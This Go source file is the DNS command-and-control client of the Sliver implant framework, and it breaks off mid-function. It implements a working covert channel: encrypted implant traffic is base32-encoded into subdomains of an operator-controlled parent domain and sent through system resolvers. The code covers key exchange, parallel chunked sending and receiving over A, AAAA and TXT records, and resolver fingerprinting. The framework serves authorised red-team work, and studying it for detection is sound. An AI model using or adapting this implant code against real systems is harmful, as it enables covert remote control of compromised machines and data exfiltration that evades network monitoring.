package dnsclient

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.

--------------------------------------------------------------------------

	*** BASE32 ***
	DNS domains are limited to 254 characters including '.' so that means
	Base 32 encoding, so (n*8 + 4) / log2(32) = 63 means we can encode 39 bytes
	per subdomain.

	Format: (subdata...).<ns domain>.<parent domain>
		[63].[63]...[ns].[parent].

	254 - len(parent) = subdata space, 128 is our worst case where the parent domain is 126 chars,
	where [63 NS . 63 TLD], so 128 / 63 = 2 * 39 bytes = 78 bytes, worst case per query

	We need to include some metadata in each request:
		Type = 2 bytes max
		ID = 4 bytes max
		Start = 4 bytes max
		Stop = 4 bytes max
		Size = 4 bytes max
		Data = 78 - (2+4+4+4+4) ~= 60 bytes per query worst case
*/

// {{if .Config.IncludeDNS}}

import (
	"crypto/rand"
	"encoding/binary"
	"errors"
	"hash/crc32"
	"net"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	// {{if .Config.Debug}}
	"log"
	// {{end}}

	"github.com/bishopfox/sliver/implant/sliver/source/cryptography"
	"github.com/bishopfox/sliver/implant/sliver/source/encoders"
	proto "github.com/bishopfox/sliver/implant/sliver/source/protobufcodec"
	"github.com/bishopfox/sliver/implant/sliver/source/util"
	"github.com/bishopfox/sliver/protobuf/dnspb"
	pb "github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/miekg/dns"
)

const (
	// Little endian
	sessionIDBitMask = 0x00ffffff // Bitwise mask to get the dns session ID
	metricsMaxSize   = 8
	queueBufSize     = 1024
	maxBootstrapSize = 16 * 1024
)

var (
	errMsgTooLong          = errors.New("{{if .Config.Debug}}Too much data to encode{{end}}")
	errInvalidDNSSessionID = errors.New("{{if .Config.Debug}}Invalid dns session id{{end}}")
	errNoResolvers         = errors.New("{{if .Config.Debug}}No resolvers found{{end}}")
	ErrTimeout             = errors.New("{{if .Config.Debug}}DNS Timeout{{end}}")
	ErrClosed              = errors.New("dns session closed")
	ErrInvalidResponse     = errors.New("invalid response")
	ErrInvalidIndex        = errors.New("invalid start/stop index")
	ErrEmptyResponse       = errors.New("empty response")
	ErrInvalidMsg          = errors.New("invalid dns message")
)

// DNSOptions - c2 specific options
type DNSOptions struct {
	QueryTimeout       time.Duration
	RetryWait          time.Duration
	RetryCount         int
	MaxErrors          int
	WorkersPerResolver int
	NoTXT              bool
	ForceResolvConf    string
	ForceResolvers     string
}

// ParseDNSOptions - Parse c2 specific options
func ParseDNSOptions(c2URI *url.URL) *DNSOptions {
	// Query timeout
	queryTimeout, err := time.ParseDuration(c2URI.Query().Get("timeout"))
	if err != nil {
		queryTimeout = time.Second * 5
	}
	// Retry wait
	retryWait, err := time.ParseDuration(c2URI.Query().Get("retry-wait"))
	if err != nil {
		retryWait = time.Second * 1
	}
	// Retry count
	retryCount, err := strconv.Atoi(c2URI.Query().Get("retry-count"))
	if err != nil {
		retryCount = 3
	}
	// Workers per resolver
	workersPerResolver, err := strconv.Atoi(c2URI.Query().Get("workers-per-resolver"))
	if err != nil || workersPerResolver < 1 {
		workersPerResolver = 2
	}
	// Max errors
	maxErrors, err := strconv.Atoi(c2URI.Query().Get("max-errors"))
	if err != nil || maxErrors < 0 {
		maxErrors = 10
	}

	return &DNSOptions{
		QueryTimeout:       queryTimeout,
		RetryWait:          retryWait,
		RetryCount:         retryCount,
		MaxErrors:          maxErrors,
		WorkersPerResolver: workersPerResolver,
		NoTXT:              strings.ToLower(c2URI.Query().Get("notxt")) == "true",
		ForceResolvConf:    c2URI.Query().Get("force-resolv-conf"),
		ForceResolvers:     c2URI.Query().Get("resolvers"),
	}
}

// DNSStartSession - Attempt to establish a connection to the DNS server of 'parent'
func DNSStartSession(parent string, opts *DNSOptions) (*SliverDNSClient, error) {
	// {{if .Config.Debug}}
	log.Printf("DNS client connecting to '%s' (timeout: %s) ...", parent, opts.QueryTimeout)
	// {{end}}
	client := NewDNSClient(parent, opts)
	err := client.SessionInit()
	if err != nil {
		return nil, err
	}
	return client, nil
}

// NewDNSClient - Initialize a new DNS client, generally you should use DNSStartSession
// instead of this function, this is exported mostly for unit testing
func NewDNSClient(parent string, opts *DNSOptions) *SliverDNSClient {
	parent = strings.TrimSuffix("."+strings.TrimPrefix(parent, "."), ".") + "."
	return &SliverDNSClient{
		metadata:        map[string]*ResolverMetadata{},
		parent:          parent,
		noTXT:           opts.NoTXT,
		forceResolvConf: opts.ForceResolvConf,
		forceResolvers:  opts.ForceResolvers,
		queryTimeout:    opts.QueryTimeout,
		retryWait:       opts.RetryWait,
		retryCount:      opts.RetryCount,
		closed:          true,

		WorkersPerResolver: opts.WorkersPerResolver,
		subdataSpace:       254 - len(parent) - (1 + (254-len(parent))/64),
		base32:             encoders.Base32Encoder{},
	}
}

// SliverDNSClient - The DNS client context
type SliverDNSClient struct {
	resolvers  []DNSResolver
	resolvConf *dns.ClientConfig
	metadata   map[string]*ResolverMetadata

	parent          string
	retryWait       time.Duration
	retryCount      int
	queryTimeout    time.Duration
	noTXT           bool
	forceResolvConf string
	forceResolvers  string
	subdataSpace    int
	dnsSessionID    uint32
	msgCount        uint32
	closed          bool

	cipherCtx          *cryptography.CipherContext
	recvQueue          chan *DNSWork
	sendQueue          chan *DNSWork
	workerPool         []*DNSWorker
	WorkersPerResolver int

	base32 encoders.Base32Encoder
}

// DNSWork - Single unit of work for DNSWorker
type DNSWork struct {
	QueryType uint16
	Domain    string
	Wg        *sync.WaitGroup
	Results   chan *DNSResult
}

// DNSResult - Result of a DNSWork unit
type DNSResult struct {
	Data []byte
	Err  error
}

// DNSWorker - Used for parallel send/recv
type DNSWorker struct {
	resolver DNSResolver
	Metadata *ResolverMetadata
	Ctrl     chan struct{}
}

// Start - Starts with worker with a given queue
func (w *DNSWorker) Start(id int, recvQueue <-chan *DNSWork, sendQueue <-chan *DNSWork) {
	go func() {
		// {{if .Config.Debug}}
		log.Printf("[dns] starting worker #%d", id)
		// {{end}}

		for {
			var work *DNSWork
			select {
			case work = <-recvQueue:
			case work = <-sendQueue:
			case <-w.Ctrl:
				return
			}
			var data []byte
			var err error

			// {{if .Config.Debug}}
			log.Printf("[dns] #%d work: %v", id, work)
			// {{end}}
			switch work.QueryType {
			case dns.TypeA:
				data, _, err = w.resolver.A(work.Domain)
			case dns.TypeAAAA:
				data, _, err = w.resolver.AAAA(work.Domain)
			case dns.TypeTXT:
				data, _, err = w.resolver.TXT(work.Domain)
			}
			if work.Results != nil {
				work.Results <- &DNSResult{data, err}
			}
			if work.Wg != nil {
				work.Wg.Done()
			}
		}
	}()
}

// ResolverMetadata - Metadata for the resolver
type ResolverMetadata struct {
	Address string
	Metrics []time.Duration
	Errors  int
}

// SessionInit - Initialize DNS session
func (s *SliverDNSClient) SessionInit() error {
	err := s.loadResolvConf()
	if err != nil {
		return err
	}
	if len(s.resolvConf.Servers) < 1 {
		// {{if .Config.Debug}}
		log.Printf("[dns] no configured resolvers!")
		// {{end}}
		return errNoResolvers
	}
	s.resolvers = []DNSResolver{}
	for _, server := range s.resolvConf.Servers {
		address, port := splitResolverAddress(server, s.resolvConf.Port)
		s.resolvers = append(s.resolvers,
			NewGenericResolver(address, port, s.retryWait, s.retryCount, s.queryTimeout, s.parent),
		)
	}
	// {{if .Config.Debug}}
	log.Printf("[dns] found resolvers: %v", s.resolvConf.Servers)
	// {{end}}

	// Generate a random session ID locally. The server will only allocate state
	// after a successful INIT, which avoids an unauthenticated session bootstrap.
	if s.dnsSessionID == 0 {
		sid, err := s.randomDNSSessionID()
		if err != nil {
			return err
		}
		s.dnsSessionID = sid
	}

	// Establish a session key with the server.
	initData, sessionKey, err := cryptography.NewKeyExchange()
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[dns] failed to initialize key exchange %v", err)
		// {{end}}
		return err
	}
	s.cipherCtx = cryptography.NewCipherContext(sessionKey)
	initMsg := &dnspb.DNSMessage{
		ID:   s.nextMsgID(),
		Type: dnspb.DNSMessageType_INIT,
	}
	setDNSMessageSize(initMsg, uint32(len(initData)))

	var respData []byte
	var initErr error
	for _, resolver := range s.resolvers {
		respData, initErr = s.sendInit(resolver, s.base32, initMsg, initData)
		if initErr != nil {
			continue
		}
		if len(respData) < 1 {
			initErr = ErrEmptyResponse
			continue
		}
		bootstrap, msgID, err := s.readBootstrap(resolver, respData)
		if err != nil {
			initErr = err
			continue
		}
		data, err := s.cipherCtx.DecryptBootstrap(bootstrap)
		if err != nil {
			initErr = err
			continue
		}
		if len(data) != 4 || binary.LittleEndian.Uint32(data) != s.dnsSessionID {
			initErr = errInvalidDNSSessionID
			continue
		}
		// A lost CLEAR is harmless: the server also retires bootstrap state on
		// the first authenticated envelope. Resolver methods retry the query.
		clearMsg, err := s.clearMsg(msgID)
		if err == nil {
			if domain, err := s.joinSubdataToParent(clearMsg); err == nil {
				_, _, _ = resolver.A(domain)
			}
		}
		initErr = nil
		break
	}
	if initErr != nil {
		// {{if .Config.Debug}}
		log.Printf("[dns] init msg send failure %v", initErr)
		// {{end}}
		return initErr
	}

	// Good to go!
	// {{if .Config.Debug}}
	log.Printf("[dns] key exchange was successful!")
	// {{end}}

	// Now that we have a server-side session, benchmark/fingerprint resolvers and
	// drop ones that error.
	s.fingerprintResolvers()
	if len(s.resolvers) < 1 {
		// {{if .Config.Debug}}
		log.Printf("[dns] no working resolvers!")
		// {{end}}
		return errNoResolvers
	}

	// {{if .Config.Debug}}
	log.Printf("[dns] starting worker(s) ...")
	// {{end}}
	s.recvQueue = make(chan *DNSWork, queueBufSize)
	s.sendQueue = make(chan *DNSWork, queueBufSize)

	// Workers per-resolver
	for i := 0; i < s.WorkersPerResolver; i++ {
		for id, resolver := range s.resolvers {
			worker := &DNSWorker{
				resolver: resolver,
				Metadata: s.metadata[resolver.Address()],
				Ctrl:     make(chan struct{}),
			}
			s.workerPool = append(s.workerPool, worker)
			worker.Start(id, s.recvQueue, s.sendQueue)
		}
	}

	s.closed = false
	return nil
}

func (s *SliverDNSClient) sendInit(resolver DNSResolver, encoder encoders.Encoder, msg *dnspb.DNSMessage, data []byte) ([]byte, error) {
	allSubdata, err := s.SplitBuffer(msg, encoder, data)
	if err != nil {
		return nil, err
	}
	resp := []byte{}
	receivedResponse := false
	for index, subdata := range allSubdata {

		var respData []byte
		var err error
		if s.noTXT {
			respData, _, err = resolver.AAAA(subdata)
		} else {
			respData, _, err = resolver.TXT(subdata)
		}
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("[dns] init msg failure %v", err)
			// {{end}}
			return nil, err
		}
		if 0 < len(respData) {
			if len(allSubdata) == 1 {
				resp = append(resp, respData...)
			} else {
				resp = respData
			}
			receivedResponse = true
		} else if len(allSubdata) == 1 || (index == len(allSubdata)-1 && !receivedResponse) {
			// {{if .Config.Debug}}
			log.Printf("[dns] no data received in response")
			// {{end}}
			return nil, ErrInvalidResponse
		}
	}
	if !receivedResponse {
		// {{if .Config.Debug}}
		log.Printf("[dns] no data received in response")
		// {{end}}
		return nil, ErrInvalidResponse
	}
	return resp, nil
}

// readBootstrap fetches the signed INIT response through the ordinary data
// chunk protocol before the parallel resolver workers have started.
func (s *SliverDNSClient) readBootstrap(resolver DNSResolver, manifestData []byte) ([]byte, uint32, error) {
	manifest, err := parseBootstrapManifest(manifestData, s.dnsSessionID)
	if err != nil {
		return nil, 0, err
	}
	chunkSize := uint32(182)
	if s.noTXT {
		chunkSize = 192
	}
	result := make([]byte, manifest.GetSize())
	for start := uint32(0); start < manifest.GetSize(); start += chunkSize {
		stop := min(start+chunkSize, manifest.GetSize())
		chunk, err := s.readBootstrapChunk(resolver, manifest.ID, start, stop, chunkSize)
		if err != nil {
			return nil, 0, err
		}
		copy(result[start:stop], chunk)
	}
	return result, manifest.ID, nil
}

func parseBootstrapManifest(data []byte, sessionID uint32) (*dnspb.DNSMessage, error) {
	if len(data) == 0 || len(data) > 64 {
		return nil, ErrInvalidResponse
	}
	manifest := &dnspb.DNSMessage{}
	if err := proto.Unmarshal(data, manifest); err != nil {
		return nil, err
	}
	if manifest.Type != dnspb.DNSMessageType_MANIFEST || manifest.GetSize() == 0 || manifest.GetSize() > maxBootstrapSize ||
		manifest.ID&sessionIDBitMask != sessionID || manifest.Start != 0 || manifest.Stop != 0 || len(manifest.Data) != 0 {
		return nil, ErrInvalidResponse
	}
	return manifest, nil
}

func (s *SliverDNSClient) readBootstrapChunk(resolver DNSResolver, msgID, start, stop, chunkSize uint32) ([]byte, error) {
	request, err := proto.Marshal(&dnspb.DNSMessage{
		Type: dnspb.DNSMessageType_DATA_TO_IMPLANT, ID: msgID, Start: start, Stop: stop,
	})
	if err != nil {
		return nil, err
	}
	encoded, err := s.base32.Encode(request)
	if err != nil {
		return nil, err
	}
	domain, err := s.joinSubdataToParent(string(encoded))
	if err != nil {
		return nil, err
	}
	var data []byte
	if s.noTXT {
		data, _, err = resolver.AAAA(domain)
	} else {
		data, _, err = resolver.TXT(domain)
	}
	if err != nil {
		return nil, err
	}
	if len(data) == 0 || len(data) > int(chunkSize)+16 {
		return nil, ErrInvalidResponse
	}
	chunk := &dnspb.DNSMessage{}
	if err := proto.Unmarshal(data, chunk); err != nil {
		return nil, err
	}
	if chunk.Start != start || len(chunk.Data) != int(stop-start) {
		return nil, ErrInvalidResponse
	}
	return chunk.Data, nil
}

// WriteEnvelope - Send an envelope to the server
func (s *SliverDNSClient) WriteEnvelope(envelope *pb.Envelope) error {
	if s.closed {
		return ErrClosed
	}
	// {{if .Config.Debug}}
	log.Printf("[dns] write envelope ...")
	// {{end}}

	envelopeData, err := proto.Marshal(envelope)
	if err != nil {
		return err
	}
	ciphertext, err := s.cipherCtx.Encrypt(envelopeData)
	if err != nil {
		return err
	}
	return s.parallelSend(ciphertext)
}

// ReadEnvelope - Recv an envelope from the server
func (s *SliverDNSClient) ReadEnvelope() (*pb.Envelope, error) {
	var respData []byte
	if s.closed {
		return nil, ErrClosed
	}
	// {{if .Config.Debug}}
	log.Printf("[dns] read envelope ...")
	// {{end}}

	resolver, _ := s.randomResolver()
	pollMsg, err := s.pollMsg()
	if err != nil {
		return nil, err
	}
	domain, err := s.joinSubdataToParent(pollMsg)
	if err != nil {
		return nil, err
	}
	// {{if .Config.Debug}}
	log.Printf("[dns] poll msg domain: %v", domain)
	// {{end}}

	if s.noTXT {
		respData, _, err = resolver.AAAA(domain)
		if err != nil {
			return nil, err
		}
	} else {
		respData, _, err = resolver.TXT(domain)
		if err != nil {
			return nil, err
		}
	}

	// {{if .Config.Debug}}
	log.Printf("[dns] read msg resp data: %v", respData)
	// {{end}}
	if len(respData) < 1 {
		// {{if .Config.Debug}}
		log.Printf("[dns] no data received in response")
		// {{end}}
		return nil, nil
	}

	dnsMsg := &dnspb.DNSMessage{}
	err = proto.Unmarshal(respData, dnsMsg)
	if err != nil {
		return nil, err
	}
	if dnsMsg.Type != dnspb.DNSMessageType_MANIFEST {
		return nil, ErrInvalidResponse
	}
	if dnsMsg.GetSize() == 0 {
		return nil, nil
	}
	ciphertext, err := s.parallelRecv(dnsMsg)
	if err != nil {
		return nil, err
	}

	plaintext, err := s.cipherCtx.Decrypt(ciphertext)
	if err != nil && err != cryptography.ErrReplayAttack {
		return nil, err
	}

	//Send clear
	clearMsg, err := s.clearMsg(dnsMsg.ID)
	if err != nil {
		return nil, err
	}
	domain, err = s.joinSubdataToParent(clearMsg)
	if err != nil {
		return nil, err
	}
	// {{if .Config.Debug}}
	log.Printf("[dns] clear msg domain: %v", domain)
	// {{end}}

	respData, _, err = resolver.A(domain)
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[dns] clear msg error: %s", err)
		// {{end}}
	}

	envelope := &pb.Envelope{}
	err = proto.Unmarshal(plaintext, envelope)
	return envelope, err
}

// Close - Close the dns session
func (s *SliverDNSClient) CloseSession() error {
	s.closed = true
	for _, worker := range s.workerPool {
		worker.Ctrl <- struct{}{}
	}
	close(s.recvQueue)
	close(s.sendQueue)
	return nil
}

// parallelSend - send a full message to teh server
func (s *SliverDNSClient) parallelSend(data []byte) error {
	msg := &dnspb.DNSMessage{
		Type: dnspb.DNSMessageType_DATA_FROM_IMPLANT,
		ID:   s.nextMsgID(),
	}
	setDNSMessageSize(msg, uint32(len(data)))

	domains, err := s.SplitBuffer(msg, s.base32, data)
	if err != nil {
		return err
	}

	wg := &sync.WaitGroup{}
	for _, domain := range domains {
		wg.Add(1)
		s.sendQueue <- &DNSWork{
			QueryType: dns.TypeA,
			Domain:    domain,
			Wg:        wg,
			Results:   nil,
		}
	}
	wg.Wait()
	return nil
}

func (s *SliverDNSClient) parallelRecv(manifest *dnspb.DNSMessage) ([]byte, error) {
	if manifest.Type != dnspb.DNSMessageType_MANIFEST {
		return nil, ErrInvalidResponse
	}

	var bytesPerTxt uint32
	if s.noTXT {
		bytesPerTxt = 192
	} else {
		bytesPerTxt = 182 // 189 with base64, -6 metadata, -1 margin
	}

	wg := &sync.WaitGroup{}
	results := make(chan *DNSResult, int(manifest.GetSize()/bytesPerTxt)+1)
	for start := uint32(0); start < manifest.GetSize(); start += bytesPerTxt {
		stop := start + bytesPerTxt
		if manifest.GetSize() < stop {
			stop = manifest.GetSize()
		}
		// {{if .Config.Debug}}
		log.Printf("[dns] parallel read (%d): %d -> %d of %d", manifest.ID, start, stop, manifest.GetSize())
		// {{end}}
		recvMsg, _ := proto.Marshal(&dnspb.DNSMessage{
			ID:    manifest.ID,
			Type:  dnspb.DNSMessageType_DATA_TO_IMPLANT,
			Start: start,
			Stop:  stop,
		})
		// This message will always fit in base32
		encodedMsg, _ := s.base32.Encode(recvMsg)
		domain, err := s.joinSubdataToParent(string(encodedMsg))
		if err != nil {
			return nil, err
		}

		wg.Add(1)

		if s.noTXT {
			s.recvQueue <- &DNSWork{
				QueryType: dns.TypeAAAA,
				Domain:    domain,
				Wg:        wg,
				Results:   results,
			}
		} else {
			s.recvQueue <- &DNSWork{
				QueryType: dns.TypeTXT,
				Domain:    domain,
				Wg:        wg,
				Results:   results,
			}
		}
	}

	// {{if .Config.Debug}}
	log.Printf("[dns] collecting read results ...")
	// {{end}}

	recvData := make(chan []byte)
	errors := []error{}
	go func() {
		// {{if .Config.Debug}}
		log.Printf("[dns] Manifest Len: %d ", manifest.GetSize())
		// {{end}}
		recvDataBuf := make([]byte, manifest.GetSize())
		for result := range results {
			if result.Err != nil {
				errors = append(errors, result.Err)
				continue
			}
			// {{if .Config.Debug}}
			log.Printf("[dns] read result data: Len: %d %v", len(result.Data), result.Data)
			// {{end}}
			recvMsg := &dnspb.DNSMessage{}
			err := proto.Unmarshal(result.Data, recvMsg)
			if err != nil {
				// {{if .Config.Debug}}
				log.Printf("[dns] unmarshal error: %s", err)
				// {{end}}
				errors = append(errors, result.Err)
				continue
			}
			// {{if .Config.Debug}}
			log.Printf("[dns] recv msg: %v", recvMsg)
			// {{end}}
			if manifest.GetSize() < recvMsg.Start || int(manifest.GetSize()) < int(recvMsg.Start)+len(recvMsg.Data) {
				// {{if .Config.Debug}}
				log.Printf("[dns] invalid index")
				// {{end}}
				errors = append(errors, ErrInvalidIndex)
				continue
			}
			copy(recvDataBuf[recvMsg.Start:], recvMsg.Data)
		}
		// {{if .Config.Debug}}
		log.Printf("[dns] all data collected: %v", recvDataBuf)
		// {{end}}
		recvData <- recvDataBuf
	}()

	// {{if .Config.Debug}}
	log.Printf("[dns] waiting for workers ...")
	// {{end}}
	wg.Wait() // All results are in the channel

	// {{if .Config.Debug}}
	log.Printf("[dns] workers completed, close results channel ...")
	// {{end}}
	close(results)

	if 0 < len(errors) {
		// {{if .Config.Debug}}
		log.Printf("[dns] read errors: %v", errors)
		// {{end}}
		return nil, errors[0]
	}

	// {{if .Config.Debug}}
	log.Printf("[dns] collecting recvData ...")
	// {{end}}
	return <-recvData, nil
}

// SplitBuffer - There's probably a fancy way to calculate this with math and shit but it's much easier to just encode bytes
// and check the length until we hit the limit
func (s *SliverDNSClient) SplitBuffer(msg *dnspb.DNSMessage, encoder encoders.Encoder, data []byte) ([]string, error) {
	if msg == nil {
		return nil, ErrInvalidMsg
	}
	subdata := []string{}
	start := 0
	stop := start
	lastLen := 0
	var encoded string
	// {{if .Config.Debug}}
	encodedSubdata := []string{}
	// {{end}}
	for index := 0; stop < len(data); index++ {
		if len(data) < index {
			panic("boundary miscalculation") // We should always be able to encode more than one byte
		}
		msg.Start = uint32(start)
		if lastLen == 0 {
			stop += int(float64(s.subdataSpace)/2) - 1 // base32 overhead is about 160%
		} else {
			stop += (lastLen - 4) // max start uint32 overhead
		}
		if len(data) <= stop {
			stop = len(data) - 1 // make sure the loop is executed at least once
		}

		// Sometimes adding a byte will result in +2 chars so we -1 the subdata space
		encoded = ""
		// {{if .Config.Debug}}
		//log.Printf("[dns] encoded: %d, subdata space: %d | stop: %d, len: %d",
		//	len(encoded), (s.subdataSpace - 1), stop, len(data))
		// {{end}}
		for len(encoded) < (s.subdataSpace-1) && stop < len(data) {
			stop++
			// {{if .Config.Debug}}
			// log.Printf("[dns] shave data [%d:%d] of %d", start, stop, len(data))
			// {{end}}
			msg.Data = data[start:stop]
			var err error
			encoded, err = encodeDNSMessage(msg, encoder)
			if err != nil {
				return nil, err
			}
			// {{if .Config.Debug}}
			// log.Printf("[dns] encoded length is %d (max: %d)", len(encoded), s.subdataSpace)
			// {{end}}
		}

		// Step back if a protobuf varint boundary caused encoded to overshoot.
		// Adding 1 byte across a varint boundary (e.g. Data length 127 to 128) grows
		// the proto by 2 bytes, which can jump base32 by +3 or +4, exceeding the
		// subdataSpace-1 guard above.
		for s.subdataSpace < len(encoded) && stop > start {
			stop--
			msg.Data = data[start:stop]
			var err error
			encoded, err = encodeDNSMessage(msg, encoder)
			if err != nil {
				return nil, err
			}
		}
		if stop <= start {
			return nil, errMsgTooLong
		}
		lastLen = len(msg.Data) // Save the amount of data that fit for the next loop

		// {{if .Config.Debug}}
		encodedSubdata = append(encodedSubdata, encoded)
		// {{end}}
		domain, err := s.joinSubdataToParent(encoded)
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("[dns] join subdata failed: %s", err)
			// {{end}}
			return nil, err
		}
		subdata = append(subdata, domain)
		start = stop
	}

	// {{if .Config.Debug}}
	total := 0
	for _, domain := range encodedSubdata {
		dnsMsg := &dnspb.DNSMessage{}
		rawData, err := encoder.Decode([]byte(domain))
		if err != nil {
			log.Printf("[dns] decode failed: %s", err)
			panic("failed to decode subdata")
		}
		proto.Unmarshal(rawData, dnsMsg)
		total += len(dnsMsg.Data)
		// log.Printf("[dns] subdata %d (%d->%d): %d bytes",
		// 	index, dnsMsg.Start, int(dnsMsg.Start)+len(dnsMsg.Data), len(dnsMsg.Data))
	}
	log.Printf("[dns] original data: %d bytes", len(data))
	log.Printf("[dns] total subdata: %d bytes", total)
	if total != len(data) {
		panic("failed to properly encode subdata")
	}
	// {{end}}

	return subdata, nil
}

func encodeDNSMessage(msg *dnspb.DNSMessage, encoder encoders.Encoder) (string, error) {
	pbMsg, err := proto.Marshal(msg)
	if err != nil {
		return "", err
	}
	encoded, err := encoder.Encode(pbMsg)
	if err != nil {
		return "", err
	}
	return string(encoded), nil
}

func (s *SliverDNSClient) randomDNSSessionID() (uint32, error) {
	// sessionID is 24-bit and must be non-zero.
	randBuf := make([]byte, 4)
	for {
		_, err := rand.Read(randBuf)
		if err != nil {
			return 0, err
		}
		sid := binary.LittleEndian.Uint32(randBuf) & sessionIDBitMask
		if sid != 0 {
			return sid, nil
		}
	}
}

func (s *SliverDNSClient) loadResolvConf() error {
	var err error
	if len(s.forceResolvConf) < 1 && s.forceResolvers == "" {
		s.resolvConf, err = dnsClientConfig()
	} else if s.forceResolvers != "" {
		// Convert the specified resolvers into a string that dns.ClientConfigFromReader can understand
		// Strip out spaces and split on commas
		resolversSlice := strings.Split(s.forceResolvers, " ")
		s.resolvConf, err = dns.ClientConfigFromReader(strings.NewReader("nameserver " + strings.Join(resolversSlice, "\nnameserver ")))
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("[dns] Error trying to use specified resolvers (%s): %s", s.forceResolvers, err.Error())
			// {{end}}
		} else {
			// {{if .Config.Debug}}
			log.Printf("[dns] Using specified DNS resolvers: %s", s.forceResolvers)
			// {{end}}
		}
	} else {
		s.resolvConf, err = dns.ClientConfigFromReader(strings.NewReader(s.forceResolvConf))
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("[dns] Error trying to use forced resolv.conf (%s): %s", s.forceResolvConf, err.Error())
			// {{end}}
		} else {
			// {{if .Config.Debug}}
			log.Printf("[dns] Using forced resolv.conf: %s", s.forceResolvConf)
			// {{end}}
		}
	}
	return err
}

func splitResolverAddress(server string, defaultPort string) (string, string) {
	server = strings.TrimSpace(server)
	if server == "" {
		return "", defaultPort
	}

	// Allow tests/operators to specify an explicit port, e.g. "127.0.0.1:5353"
	// or "[::1]:5353". Raw IPv6 addresses in resolv.conf typically do not include
	// a port and will fail SplitHostPort, in which case we fall back to defaultPort.
	if host, port, err := net.SplitHostPort(server); err == nil {
		return host, port
	}
	if strings.HasPrefix(server, "[") && strings.HasSuffix(server, "]") {
		return strings.TrimSuffix(strings.TrimPrefix(server, "["), "]"), defaultPort
	}
	return server, defaultPort
}

// Joins subdata to the parent domain, you must have already done the math to
// ensure the subdata can fit in the domain
func (s *SliverDNSClient) joinSubdataToParent(subdata string) (string, error) {
	if s.subdataSpace < len(subdata) {
		return "", errMsgTooLong // For sure won't fit after we add '.'
	}
	subdomains := []string{}
	for index := 0; index < len(subdata); index += 63 {
		stop := index + 63
		if len(subdata) < stop {
			stop = len(subdata)
		}
		subdomains = append(subdomains, subdata[index:stop])
	}
	// s.parent already has a leading '.'
	domain := strings.Join(subdomains, ".") + s.parent
	if 254 < len(domain) {
		return "", errMsgTooLong
	}
	return domain, nil
}

func (s *SliverDNSClient) pollMsg() (string, error) {
	nonceBuf := make([]byte, 8)
	rand.Read(nonceBuf)
	pollMsg, _ := proto.Marshal(&dnspb.DNSMessage{
		ID:   s.dnsSessionID,
		Type: dnspb.DNSMessageType_POLL,
		Data: nonceBuf,
	})
	msg, _ := s.base32.Encode(pollMsg)
	return string(msg), nil
}

func (s *SliverDNSClient) clearMsg(msgId uint32) (string, error) {
	nonceBuf := make([]byte, 8)
	rand.Read(nonceBuf)
	clearMsg, _ := proto.Marshal(&dnspb.DNSMessage{
		ID:   msgId,
		Type: dnspb.DNSMessageType_CLEAR,
		Data: nonceBuf,
	})
	msg, _ := s.base32.Encode(clearMsg)
	return string(msg), nil
}

// fingerprintResolver - Fingerprints resolve to validate base32 transport.
func (s *SliverDNSClient) fingerprintResolvers() {
	wg := &sync.WaitGroup{}
	// {{if .Config.Debug}}
	log.Printf("[dns] Fingerprinting %d resolver(s) ...", len(s.resolvers))
	// {{end}}
	results := make(chan *ResolverMetadata)
	for id, resolver := range s.resolvers {
		wg.Add(1)
		go s.fingerprintResolver(id, wg, results, resolver)
	}
	done := make(chan struct{})
	go func() {
		for result := range results {
			s.metadata[result.Address] = result
		}
		done <- struct{}{}
	}()
	wg.Wait()
	close(results)
	<-done // Ensure the result collection goroutine is done

	// {{if .Config.Debug}}
	for _, result := range s.metadata {
		log.Printf("[dns] %s: avg rtt %s, errors %d",
			result.Address, s.averageRtt(result), result.Errors)
	}
	// {{end}}

	// NOTE: In the future we may want to add a configurable error threshold for now
	// if we encounter any errors we don't use the resolver.
	workingResolvers := []DNSResolver{}
	for _, resolver := range s.resolvers {
		meta := s.metadata[resolver.Address()]
		if 0 < meta.Errors {
			// {{if .Config.Debug}}
			log.Printf("[dns] WARNING: removing resolver %s (too many errors)", resolver.Address())
			// {{end}}
			continue
		}
		workingResolvers = append(workingResolvers, resolver)
	}
	s.resolvers = workingResolvers
}

// Fingerprints a single resolver to measure RTT and validate base32 transport.
func (s *SliverDNSClient) fingerprintResolver(id int, wg *sync.WaitGroup, results chan<- *ResolverMetadata, resolver DNSResolver) {
	defer wg.Done()
	meta := &ResolverMetadata{
		Address: resolver.Address(),
		Metrics: []time.Duration{},
		Errors:  0,
	}
	s.benchmark(id, resolver, meta)
	results <- meta
}

func (s *SliverDNSClient) benchmark(id int, resolver DNSResolver, meta *ResolverMetadata) {
	for index := 0; index < metricsMaxSize/2; index++ {
		finger, fingerChecksum, err := s.fingerprintMsg(id)
		if err != nil {
			meta.Errors++
			// {{if .Config.Debug}}
			log.Printf("[dns (%d)] failed to marshal fingerprint msg: %v", id, err)
			// {{end}}
			continue
		}
		encodedValue, _ := s.base32.Encode(finger)
		domain, err := s.joinSubdataToParent(string(encodedValue))
		if err != nil {
			meta.Errors++
			// {{if .Config.Debug}}
			log.Printf("[dns (%d)] failed to encode subdata: %s", id, err)
			// {{end}}
			continue
		}
		data, rtt, err := resolver.A(domain)
		if err != nil || len(data) < 1 {
			meta.Errors++
			// {{if .Config.Debug}}
			log.Printf("[dns (%d)] resolver failed: %s", id, err)
			// {{end}}
			continue
		}

		if fingerChecksum != binary.LittleEndian.Uint32(data) {
			meta.Errors++
			// {{if .Config.Debug}}
			log.Printf("[dns (%d)] error checksum mismatch expected: %d, got: %d",
				id, fingerChecksum, binary.LittleEndian.Uint32(data))
			// {{end}}
			continue
		}
		s.recordMetrics(meta, rtt)
	}
}

func (s *SliverDNSClient) fingerprintMsg(id int) ([]byte, uint32, error) {
	data := make([]byte, 8)
